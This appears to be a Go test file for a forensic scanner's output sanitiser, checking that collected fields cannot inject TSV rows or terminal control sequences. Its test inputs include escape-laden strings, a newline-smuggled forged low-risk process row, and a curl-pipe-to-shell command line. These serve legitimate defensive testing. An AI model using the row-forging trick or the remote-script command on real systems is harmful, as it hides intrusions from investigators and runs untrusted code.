package main

import (
	"bytes"
	"strings"
	"testing"
	"unicode/utf8"

	"guardian/internal/collector"
)

// evilField 把已知的几种手法塞在一个值里：制表符拆列、换行注入行、ESC 与退格改屏幕、
// C1 的 CSI、双向覆盖、零宽字符、以及一个非法 UTF-8 字节。
//
// 六张表的列数测试给每个字段都塞这一个值，所以漏包任何一个字段都会让那张表的列数或
// 行数当场不对——这正是这次改动最可能出的错：safeField 本身容易写对，二十来个字段里
// 漏掉一个才是真正会发生的事。
//
// 不可见的那几个一律用 \u 写，不写裸字符。写裸的读代码的人看不出那里有东西，而 Go
// 编译器还会直接拒绝源码里的裸 BOM（illegal byte order mark）——测不可见字符的用例，
// 本来就不该用不可见字符来写。
const evilField = "head\tTAB\nLF\rCR\x1b[2KESC\x08BS\x00NUL\x7fDEL" +
	"\u009bCSI\u202eRTLO\u200bZWSP\ufeffBOM\xffRAW tail"

// tsvTables printTable 的六个维度和各自的列数。
var tsvTables = []struct {
	dim  string
	cols int
}{
	{"processes", 6},
	{"connections", 8},
	{"persistence", 4},
	{"accounts", 5},
	{"eventlogs", 5},
	{"filetimeline", 5},
}

// evilScanResult 每个维度一条记录，每个字符串字段都塞满 evilField。
func evilScanResult() collector.ScanResult {
	return collector.ScanResult{
		// 主机那一行同样是被调查机器上的内容，不是本工具的话：Platform 与 PlatformVer
		// 在 Linux 上来自 /etc/os-release——一个普通文本文件，拿下这台机器的人改得动。
		Host: collector.HostInfo{
			Hostname: evilField, OS: evilField, Platform: evilField,
			PlatformVer: evilField, KernelArch: evilField,
		},
		ToolVersion: evilField,
		ScanTime:    evilField,
		// RiskReasons 和 ProcessName 只有控制台那条路会打，TSV 里没有它们的列。留空的话
		// printSummary 里那几处 safeFieldSlice 漏包了也没人发现——破坏点验证会当场变成
		// 一句空话。判定理由恰恰是最该清洗的一列：它经常把命令行片段原样嵌进去当证据。
		Processes: []collector.ProcessInfo{{
			PID: 1, PPID: 2, RiskLevel: collector.RiskHigh,
			Name: evilField, Exe: evilField, Cmdline: evilField,
			RiskReasons: []string{evilField},
		}},
		Connections: []collector.Connection{{
			Proto: evilField, LocalAddr: evilField, LocalPort: 1,
			RemoteAddr: evilField, RemotePort: 2, Status: evilField,
			PID: 3, RiskLevel: collector.RiskHigh,
			ProcessName: evilField, RiskReasons: []string{evilField},
		}},
		Persistence: []collector.PersistenceItem{{
			RiskLevel: collector.RiskHigh,
			Category:  evilField, Name: evilField, Command: evilField,
			RiskReasons: []string{evilField},
		}},
		Accounts: []collector.AccountItem{{
			Username: evilField, UID: 0, Shell: evilField,
			PasswdStatus: evilField, RiskLevel: collector.RiskHigh,
			RiskReasons: []string{evilField},
		}},
		EventLogs: []collector.EventLogItem{{
			Time: evilField, Channel: evilField, RiskLevel: collector.RiskHigh,
			Category: evilField, Detail: evilField,
			RiskReasons: []string{evilField},
		}},
		FileTimeline: []collector.FileTimelineItem{{
			ModTime: evilField, TrustTime: evilField, Timestomp: true,
			RiskLevel: collector.RiskHigh, Path: evilField, Size: 1,
		}},
	}
}

// TestPrintTableKeepsColumnCount 六张表的每一行都必须切出固定的列数。
//
// 走真正的 printTable，不在测试里另拼一份列。TSV 那几行的问题从来不是拼错格式串——
// 是某个字段忘了包 safeField，而复制一份列到测试里恰好测不到这个：测的是那份副本。
func TestPrintTableKeepsColumnCount(t *testing.T) {
	res := evilScanResult()
	for _, tc := range tsvTables {
		t.Run(tc.dim, func(t *testing.T) {
			var buf bytes.Buffer
			printTable(&buf, res, tc.dim)
			out := buf.String()
			lines := strings.Split(strings.TrimSuffix(out, "\n"), "\n")
			if len(lines) != 2 {
				t.Fatalf("表头 + 一条记录应当是 2 行，实际 %d 行——有字段把换行带进了输出：\n%q",
					len(lines), out)
			}
			for i, ln := range lines {
				if got := strings.Count(ln, "\t") + 1; got != tc.cols {
					t.Errorf("第 %d 行切出 %d 列，应为 %d 列——有字段把制表符带进了输出：\n%q",
						i+1, got, tc.cols, ln)
				}
			}
		})
	}
}

// TestPrintTableCannotBeRowInjected 一条记录不能在 TSV 里变成两行。
//
// 六张表里最要紧的一条，因为它不是排版问题而是伪造。攻击者能决定自己进程的命令行长
// 什么样；命令行里放一个换行，这条记录在 TSV 里就成了两行，第二行的全部内容由他决定。
// 他会把它写成一条 risk=low 的正常记录：筛查的人 awk '$3=="high"' 或者 grep 一遍 high，
// 这个进程不在结果里。而输出本身看不出任何异常——行数是整的，列数是对的，每一行都
// 长得像真的。
func TestPrintTableCannotBeRowInjected(t *testing.T) {
	// 换行之后那一段，按 processes 的六列拼成一条毫无破绽的正常记录。
	const forged = "sleep 1\n0\t0\tlow\tsvchost.exe\tC:\\Windows\\System32\\svchost.exe\t-"
	res := collector.ScanResult{Processes: []collector.ProcessInfo{{
		PID: 1337, PPID: 1, RiskLevel: collector.RiskHigh,
		Name: "evil.exe", Exe: "/tmp/evil", Cmdline: forged,
	}}}

	var buf bytes.Buffer
	printTable(&buf, res, "processes")
	out := buf.String()

	lines := strings.Split(strings.TrimSuffix(out, "\n"), "\n")
	if len(lines) != 2 {
		t.Fatalf("一条记录应当只占一行（表头 + 数据 = 2 行），实际 %d 行：\n%q", len(lines), out)
	}
	// 分开断言：行数对了也可能是别的原因，这一条钉的是那条伪造记录确实没能立住。
	for _, ln := range lines {
		if strings.HasPrefix(ln, "0\t0\tlow\t") {
			t.Errorf("伪造的 risk=low 记录成了独立的一行：\n%q", ln)
		}
	}
	if !strings.Contains(out, "1337") {
		t.Error("真实的那条高危记录不见了")
	}
}

// TestPrintSummaryEmitsNoControlChars 控制台那条路的输出里不能出现能改屏幕的字符。
//
// printTable 的两条测试靠列数和行数把关，控制台这条路既没有列也没有固定行数，结构上
// 钉不住，于是换一个断言：整段输出里除了换行，一个控制字符都不该有。这条断言同时覆盖
// printSummary 打的十几个字段——漏包任何一个，evilField 里的 ESC 就会原样落进输出。
//
// 判据刻意不调用 fieldEscape 或 fieldIsClean。那两个是被测代码的一部分，拿它们当判据
// 的话它们错了测试会跟着一起错——上一轮破坏点里就出现过这种情形。这里显式列出不许出现
// 的字符，判据独立于实现。
func TestPrintSummaryEmitsNoControlChars(t *testing.T) {
	var buf bytes.Buffer
	printSummary(&buf, evilScanResult())
	out := buf.String()

	// 自检：那些条目必须真的被打出来过，否则下面的断言在一段空输出上全会通过。这不是
	// 假设——实机 A/B 头两轮都栽在这里：printSummary 只列 high/medium，而当时造出来的
	// 进程是 info，一行都没打出来，两个版本于是「都很干净」。
	// 触发时先看是不是这个原因，其次才是有人改了 [TAB] 这个记号本身。
	if !strings.Contains(out, "[TAB]") {
		t.Fatalf("输出里找不到 [TAB] 记号：要么那几条记录没被打出来，要么转义记号被改了。"+
			"两种情况下这个测试都不再有效。输出：\n%q", out)
	}

	// 换行是正常排版，其余 ASCII 控制字符一个都不该有。制表符也算：printSummary 的格式
	// 串里本来就没有 \t，出现了就只能是某个字段带进来的。
	if i := strings.IndexAny(out, "\t\r\x00\x08\x1b\x7f"); i >= 0 {
		t.Errorf("输出第 %d 字节是控制字符 %q，有字段没过 safeField", i, out[i])
	}
	// 不破坏结构、只骗眼睛的那几个，逐个点名。用码位构造，不写转义字面量。
	for _, cp := range []rune{0x009B, 0x200B, 0x202E, 0xFEFF} {
		if strings.ContainsRune(out, cp) {
			t.Errorf("输出里出现了 U+%04X，有字段没过 safeField", cp)
		}
	}
	if !utf8.ValidString(out) {
		t.Error("输出不是合法 UTF-8，有字段把原始字节带了出来")
	}
}

// TestSafeFieldLeavesCleanValuesAlone 干净的值必须原样返回。
//
// 那条 Windows 路径是防回归钉。让输出严格可逆的办法是连反斜杠一起转义，代价是每条
// 路径都变成 C:\\Windows\\System32——本工具在 Windows 上跑，路径无处不在，而且下游
// grep "C:\Windows" 会全部失效。哪天有人觉得可逆更重要而改了方案，这条先红。
func TestSafeFieldLeavesCleanValuesAlone(t *testing.T) {
	clean := []string{
		"",
		"svchost.exe",
		`C:\Windows\System32\cmd.exe /c whoami`,
		"/usr/bin/curl -s http://1.2.3.4/a.sh | sh",
		"计划任务：每日备份到 D:\\backup",
		"进程画像 🦊 含 emoji",
		"a b  c   d", // 连续空格不该被折叠：折叠会改变字段内容
	}
	for _, s := range clean {
		if got := safeField(s); got != s {
			t.Errorf("safeField(%q) = %q，干净的值应当原样返回", s, got)
		}
	}
}

// TestSafeFieldEscapes 逐类确认转义结果。
func TestSafeFieldEscapes(t *testing.T) {
	cases := []struct{ name, in, want string }{
		// 破坏 TSV 结构的三个。
		{"制表符", "a\tb", "a[TAB]b"},
		{"换行", "a\nb", "a[LF]b"},
		{"回车", "a\rb", "a[CR]b"},

		// 改终端显示的。ESC 后面的 [2K 是普通字符，不该动。
		{"ESC", "a\x1b[2Kb", "a[ESC][2Kb"},
		{"退格", "a\x08b", "a[BS]b"},
		{"NUL", "a\x00b", "a[NUL]b"},
		{"DEL", "a\x7fb", "a[DEL]b"},
		{"其余 C0 落到码位形式", "a\x0bb", "a[0x0B]b"},
		{"C1 的 CSI", "a\u009bb", "a[U+009B]b"},

		// 只骗眼睛、不破坏结构的。
		{"双向覆盖", "a\u202eb", "a[U+202E]b"},
		{"零宽空格", "a\u200bb", "a[U+200B]b"},
		{"字段中间的 BOM", "a\ufeffb", "a[U+FEFF]b"},

		// 非法 UTF-8 字节：不对应任何字符，所以记成字节而不是码位。
		{"非法 UTF-8 字节", "a\xffb", "a[0xFF]b"},
	}
	for _, c := range cases {
		t.Run(c.name, func(t *testing.T) {
			if got := safeField(c.in); got != c.want {
				t.Errorf("safeField(%q) = %q，want %q", c.in, got, c.want)
			}
		})
	}
}

// TestSafeFieldOutputIsItselfClean 清洗的结果必须自己是干净的，且再清洗一次不变。
//
// 幂等是这里真正要的性质：清洗后的值会被写进 TSV、再被别的工具读回来、可能又流回某个
// 输出。不幂等的话 [TAB] 会一轮轮变成 [[TAB]TAB]，而这种走样只在多跑一次之后才看得见。
//
// 「结果自己是干净的」这一半原先拿 fieldIsClean 当判据，那是循环论证：它本身就是被测
// 代码，把它改成恒假这条测试会变红，但红的原因是判据坏了，不是 safeField 的行为变了。
// 破坏点验证里就是这么暴露出来的。换成显式字符集，判据独立于实现。
func TestSafeFieldOutputIsItselfClean(t *testing.T) {
	for _, s := range []string{evilField, "a\tb", "\x1b[31m", "\u202egpj.exe", "\xff\xfe"} {
		got := safeField(s)
		if i := strings.IndexAny(got, "\t\n\r\x00\x08\x1b\x7f"); i >= 0 {
			t.Errorf("safeField(%q) = %q，结果第 %d 字节仍是控制字符", s, got, i)
		}
		for _, cp := range []rune{0x009B, 0x200B, 0x202E, 0xFEFF} {
			if strings.ContainsRune(got, cp) {
				t.Errorf("safeField(%q) = %q，结果里仍有 U+%04X", s, got, cp)
			}
		}
		if !utf8.ValidString(got) {
			t.Errorf("safeField(%q) = %q，结果不是合法 UTF-8", s, got)
		}
		if again := safeField(got); again != got {
			t.Errorf("safeField 不幂等：%q -> %q -> %q", s, got, again)
		}
	}
}

// TestNoRuneSurvivesAsSeparator 穷举所有合法码位，确认没有一个能带出分隔符或改屏幕。
//
// 上面那张用例表是我想到的那些，这一条回答「你确定没漏吗」：Unicode 有十几万个码位，
// 靠列举永远说不清楚漏没漏。跑满一遍不到一秒。
func TestNoRuneSurvivesAsSeparator(t *testing.T) {
	for r := rune(0); r <= utf8.MaxRune; r++ {
		if !utf8.ValidRune(r) {
			continue // 代理区，编不进合法 UTF-8
		}
		got := safeField(string(r))
		if strings.ContainsAny(got, "\t\n\r\x1b\x08\x00\x7f") {
			t.Fatalf("U+%04X 清洗后仍带出控制字符：%q", r, got)
		}
	}
}

// TestRiskLevelConstantsNeedNoEscaping RiskLevel 是 printTable 里唯一不过 safeField 的
// 字符串字段，理由是它的值域只有本包这四个常量。这条断言把那个「理由」变成可验证的东西：
// 哪天有人加了个带特殊字符的等级，或者把它改成能装外部文本的字段，这里先红。
func TestRiskLevelConstantsNeedNoEscaping(t *testing.T) {
	for _, lv := range []collector.RiskLevel{
		collector.RiskInfo, collector.RiskLow, collector.RiskMedium, collector.RiskHigh,
	} {
		if got := safeField(string(lv)); got != string(lv) {
			t.Errorf("RiskLevel %q 需要转义（清洗后是 %q），printTable 里它没过 safeField", lv, got)
		}
	}
}

// TestSafeFieldSlice 判定理由那一列的清洗。
func TestSafeFieldSlice(t *testing.T) {
	t.Run("每个元素都清洗", func(t *testing.T) {
		in := []string{"正常理由", "命令行可疑：a\tb", "父进程已退出"}
		got := safeFieldSlice(in)
		if len(got) != len(in) {
			t.Fatalf("长度变了：%d -> %d", len(in), len(got))
		}
		if got[1] != "命令行可疑：a[TAB]b" {
			t.Errorf("got[1] = %q", got[1])
		}
		if got[0] != in[0] || got[2] != in[2] {
			t.Error("干净的元素被改动了")
		}
		if in[1] != "命令行可疑：a\tb" {
			t.Error("原切片被就地改写了，调用方的数据不该被动")
		}
	})

	t.Run("干净的切片不重新分配", func(t *testing.T) {
		in := []string{"a", "b", "c"}
		got := safeFieldSlice(in)
		if len(got) != len(in) || &got[0] != &in[0] {
			t.Error("全部干净时应当原样返回同一个切片")
		}
	})
}
